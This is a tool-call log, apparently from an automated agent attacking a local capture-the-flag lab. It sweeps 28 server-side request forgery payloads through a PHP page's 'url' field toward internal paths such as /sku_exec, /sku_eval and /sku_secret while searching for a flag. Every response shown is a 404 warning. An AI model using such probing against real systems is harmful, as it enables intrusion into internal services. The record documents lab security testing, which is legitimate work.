# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3N5izWB1FqCRhfyRhQGWEAV7f02
- **Identifier**: sweep_sku_prefix_paths

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form:
    url: http://skumodel:4455{{params(p)}}
fuzztag: true
https: auto
identifier: ""
max-body-size: 160
max-requests: 28
method: POST
query: {}
redirect-times: 3
regexp-match: flag\{|"status"
runtime_id: a14c7aab-d970-45dd-8dce-f4f98cfef542
timeout: 15
url: http://127.0.0.1:8081/sku_url.php
variables:
    p:
        - /sku_remote
        - /sku_function
        - /sku_call
        - /sku_exec
        - /sku_run
        - /sku_eval
        - /sku_command
        - /sku_read
        - /sku_file
        - /sku_files
        - /sku_download
        - /sku_upload
        - /sku_get
        - /sku_set
        - /sku_query
        - /sku_find
        - /sku_lookup
        - /sku_dump
        - /sku_debug
        - /sku_env
        - /sku_config
        - /sku_flag
        - /sku_secret
        - /sku_admin
        - /sku_batch
        - /sku_bulk
        - /sku_import
        - /sku_export
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 789,
      "duration_ms": 25,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "flag\\{|\"status\"",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 45\r\n\r\nurl=http%3A%2F%2Fskumodel%3A4455%2Fsku_remote",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 295,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Sun, 06 Dec 2026 07:53:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 789\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/sku_remote): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://skumodel:4455/sku_remote\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.18.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-4018314990.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Sun, 06 Dec 2026 07:53:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; ",
      "response_received": true,
      "response_size": 987,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 793,
      "duration_ms": 19,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "flag\\{|\"status\"",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 47\r\n\r\nurl=http%3A%2F%2Fskumodel%3A4455%2Fsku_function",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 297,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Sun, 06 Dec 2026 07:53:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 793\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/sku_function): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://skumodel:4455/sku_function\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.18.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-327813184.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Sun, 06 Dec 2026 07:53:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; ",
      "response_received": true,
      "response_size": 991,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 785,
      "duration_ms": 35,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "flag\\{|\"status\"",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 43\r\n\r\nurl=http%3A%2F%2Fskumodel%3A4455%2Fsku_call",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 293,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Sun, 06 Dec 2026 07:53:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 785\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/sku_call): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://skumodel:4455/sku_call\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.18.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-3108220987.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Sun, 06 Dec 2026 07:53:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; ",
      "response_received": true,
      "response_size": 983,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 785,
      "duration_ms": 28,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "flag\\{|\"status\"",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 43\r\n\r\nurl=http%3A%2F%2Fskumodel%3A4455%2Fsku_exec",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 293,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Sun, 06 Dec 2026 07:53:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 785\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/sku_exec): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://skumodel:4455/sku_exec\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.18.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-1450175418.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Sun, 06 Dec 2026 07:53:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; ",
      "response_received": true,
      "response_size": 983,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 783,
      "duration_ms": 31,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "flag\\{|\"status\"",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 42\r\n\r\nurl=http%3A%2F%2Fskumodel%3A4455%2Fsku_run",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 292,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Sun, 06 Dec 2026 07:53:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 783\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/sku_run): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://skumodel:4455/sku_run\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.18.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-35584361.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Sun, 06 Dec 2026 07:53:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; ",
      "response_received": true,
      "response_size": 981,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 785,
      "duration_ms": 34,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "flag\\{|\"status\"",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 43\r\n\r\nurl=http%3A%2F%2Fskumodel%3A4455%2Fsku_eval",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 293,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Sun, 06 Dec 2026 07:53:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 785\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/sku_eval): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://skumodel:4455/sku_eval\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.18.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-1220417804.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Sun, 06 Dec 2026 07:53:13 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; ",
      "response_received": true,
      "response_size": 983,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.

... [truncated 33487 tokens, 112255 bytes and 1747 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

261206-153746_pid1470107/temp/http-response-1115505689.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Sun, 06 Dec 2026 07:53:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; 
Regexp Match: not found

--- Request #10 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 787 bytes
Duration: 36ms
request #10 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 44

url=http%3A%2F%2Fskumodel%3A4455%2Fsku_files
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-3370761111.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Sun, 06 Dec 2026 07:53:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; 
Regexp Match: not found

--- Request #11 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 793 bytes
Duration: 24ms
request #11 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 47

url=http%3A%2F%2Fskumodel%3A4455%2Fsku_download
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-545538260.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Sun, 06 Dec 2026 07:53:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; 
Regexp Match: not found

--- Request #12 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 789 bytes
Duration: 28ms
request #12 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 45

url=http%3A%2F%2Fskumodel%3A4455%2Fsku_upload
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-1171813841.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Sun, 06 Dec 2026 07:53:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; 
Regexp Match: not found

--- Request #13 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 783 bytes
Duration: 29ms
request #13 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 42

url=http%3A%2F%2Fskumodel%3A4455%2Fsku_get
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-981633176.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Sun, 06 Dec 2026 07:53:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; 
Regexp Match: not found

--- Request #14 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 783 bytes
Duration: 23ms
request #14 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 42

url=http%3A%2F%2Fskumodel%3A4455%2Fsku_set
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-745970709.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Sun, 06 Dec 2026 07:53:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; 
Regexp Match: not found

--- Request #15 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 787 bytes
Duration: 24ms
request #15 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 44

url=http%3A%2F%2Fskumodel%3A4455%2Fsku_query
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-1620060197.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Sun, 06 Dec 2026 07:53:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; 
Regexp Match: not found

--- Request #16 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 785 bytes
Duration: 29ms
request #16 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 43

url=http%3A%2F%2Fskumodel%3A4455%2Fsku_find
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-1456730350.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Sun, 06 Dec 2026 07:53:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; 
Regexp Match: not found

--- Request #17 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 789 bytes
Duration: 46ms
request #17 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 45

url=http%3A%2F%2Fskumodel%3A4455%2Fsku_lookup
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-1260920923.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Sun, 06 Dec 2026 07:53:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; 
Regexp Match: not found

--- Request #18 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 785 bytes
Duration: 26ms
request #18 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 43

url=http%3A%2F%2Fskumodel%3A4455%2Fsku_dump
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-362423175.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Sun, 06 Dec 2026 07:53:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; 
Regexp Match: not found

--- Request #19 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 787 bytes
Duration: 28ms
request #19 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 44

url=http%3A%2F%2Fskumodel%3A4455%2Fsku_debug
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-3871943510.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Sun, 06 Dec 2026 07:53:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; 
Regexp Match: not found

--- Request #20 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 783 bytes
Duration: 30ms
request #20 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 42

url=http%3A%2F%2Fskumodel%3A4455%2Fsku_env
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-3461403942.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Sun, 06 Dec 2026 07:53:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
